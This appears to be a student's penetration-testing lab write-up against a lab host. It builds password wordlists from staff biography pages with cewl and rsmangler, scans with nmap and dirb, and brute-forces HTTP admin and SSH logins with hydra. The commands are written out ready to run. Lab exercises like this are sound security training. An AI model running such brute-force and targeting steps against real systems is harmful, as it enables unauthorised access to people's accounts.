# Scenario
10.0.5.21 has a listing of bios that can in turn be used in information gathering.  If successful you can gain access to hidden resources and possibly login or two.

# Deliverable 1
`nslookup 10.0.5.21 10.0.5.22`

# Password Guessing
Running some quick tests to try and uncover a few accounts that may be using easy-to-guess passwords may provide a simple initial foothold.  We will come back to other password-cracking techniques later in the exploit stage - as many of them are more beneficial once you have some access to the systems.

# Wordlists and Dictionaries

Password-guessing tools use wordlists/dictionaries to test combinations of usernames and passwords. Many files are available to download but crawling websites is a valuable way to gather words/usernames that may be uniquely associated with a particular organization.

#cewl
The Custom Wordlist Generator(cewl) included in Kali, crawls websites and creates a custom wordlist.  Spend some time reading the man page.  You must play with the depth flag to single out a member's biography.  Cewl has some issues and we will work through them as they appear.

Use cewl to create a custom wordlist for the shire bio pages of Frodo, Pippin, Bilbo, and Samwise from http://10.0.5.21/bios.  Make sure you crawl the full page as opposed to the shortened version.

```
cewl -d 1 -v http://10.0.5.21/bios/frodo -w frodoPass.txt
cewl -d 1 -v http://10.0.5.21/bios/pippin -w pippinPass.txt
cewl -d 1 -v http://10.0.5.21/bios/bilbo -w bilboPass.txt
cewl -d 1 -v http://10.0.5.21/bios/samwise -w samwisePass.txt
```

# Mangling the Wordlist
Making variants of your list of plaintext words is useful.  Cagey users want an easy to remember password but they also want to obfuscate it just a bit to feel secure.

# rsmangler
* rsmangler is a tool that takes wordlists and "mangles" them by adding, leet speak, numbers, years, mix case, special characters and various other flags.

* Read the man page for rsmangler: Note that switches disable certain "mangles"
* Select the 4-5 most unique words for each of the target users (so, create 4 lists total)
* Run rsmangler on each list - in the interest of time
* password sizes will range from 9-12 characters (use min/max)
* Ideally, you should have a list under 1,500 entries
* The Linux "wc" command (aka word count) can show you how many lines are in a file
* Record the command you used


# Password Guessing
Deliverable 2
`sudo nmap -sV 10.0.5.21`

# Deliverable 3
`sudo dirb http://10.0.5.21 -r -w`

# Deliverable 4
I went to the 10.0.5.21/admin and I tried the testing
DONE

# Cracking the http password
## Deliverable 5
```
hydra -l bilbo -P bilbo.mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
hydra -l samwise -P samwise.mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
hydra -l pippin -P pippin.mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
hydra -l frodo -P frodo.mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
```

# Brute Forcing System Accounts
## Deliverable 6
```
This will take a long time, it took me 20 hours to find the passwords.
hydra -l pippin.took -P pippin.mangled.txt 10.0.5.21 -t 4 ssh
hydra -l bilbo.baggins -P bilbo.mangled.txt 10.0.5.21 -t 4 ssh
hydra -l samwise.gamgee -P samwise.mangled.txt 10.0.5.21 -t 4 ssh
hydra -l frodo.baggins -P frodo.mangled.txt 10.0.5.21 -t 4 ssh
```

